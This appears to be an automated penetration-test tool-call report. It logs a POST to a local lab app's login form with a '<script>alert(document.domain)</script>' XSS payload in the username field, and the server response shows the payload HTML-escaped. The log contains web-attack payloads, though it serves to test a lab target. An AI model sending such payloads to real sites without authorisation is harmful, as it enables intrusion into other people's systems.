# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-1
- **Identifier**: login_xss_post_script_tag
- **Call ID**: 3ELKR2RyzJbUh2InmNUF1YuH70y

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: csrftoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg'
https: auto
keyword: <script>
method: POST
post-params: csrfmiddlewaretoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg&username=<script>alert(document.domain)</script>&password=testpass
redirect-times: 0
regexp-match: <script>alert\(document\.domain\)</script>|<img src=x onerror=alert\(1\)>|Content-Security-Policy|X-XSS-Protection
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32790/accounts/login/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32790/accounts/login/)
[info] request packet (441 bytes):
POST /accounts/login/ HTTP/1.1
Host: 127.0.0.1:32790
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: csrftoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg
Content-Type: application/x-www-form-urlencoded
Content-Length: 133

csrfmiddlewaretoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg&username=%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E&password=testpass
[info] remote 127.0.0.1:32790 is open
[info] dns: 170ns, connect: 134.444µs, server: 324.164929ms, total: 325.428725ms
[info] response: HTTP/1.1 200 OK (body size: 2430)
[info] request packet [size:441] saved to /home/djx/yakit-projects/temp/http-request-1296099400.txt
[info] response packet [size:2863] saved to /home/djx/yakit-projects/temp/http-response-1635217782.txt
[info] response packet (2863 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 07:13:18 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  csrftoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg; expires=Thu, 27 May 2027 07:13:18 GMT; Max-Age=31449600; Path=/; SameSite=Lax
Content-Length: 2430

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <!-- Bootstrap CSS -->
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        input {
          width: 100%;
        }
        .gallery {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 20px;
            margin-top: 20px;
        }
        .gallery-item {
            border: 1px solid #ccc;
            padding: 10px;
            text-align: center;
        }
        .gallery-item img {
            max-width: 100%;
            height: auto;
        }
    </style>
    
    
</head>
<body>
        
    

<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>

<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2 class="mb-4 text-center">Login</h2>
            <form method="post" class="needs-validation" novalidate>
                <input type="hidden" name="csrfmiddlewaretoken" value="QFPJEYt0jwaihQqa3AA2rIppBORu63AcQVqALUnMto0FQWa56mL03FraNvHVdiCi">
                <div class="form-group">
                    <label for="id_username">Email:</label>
                    <input type="text" name="username" value="&lt;script&gt;alert(document.domain)&lt;/script&gt;" autofocus autocapitalize="none" autocomplete="username" maxlength="150" required id="id_username">
                </div>
                <div class="form-group">
                    <label for="id_password">Password:</label>
                    <input type="password" name="password" autocomplete="current-password" required id="id_password">
                </div>
                <button type="submit" class="btn btn-primary btn-block">Login</button>
            </form>
        </div>
    </div>
</div>



    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>

[info] searching keyword pattern: <script>
[info] searching regexp pattern: <script>alert\(document\.domain\)</script>|<img src=x onerror=alert\(1\)>|Content-Security-Policy|X-XSS-Protection
``````````

## STDERR

(empty)
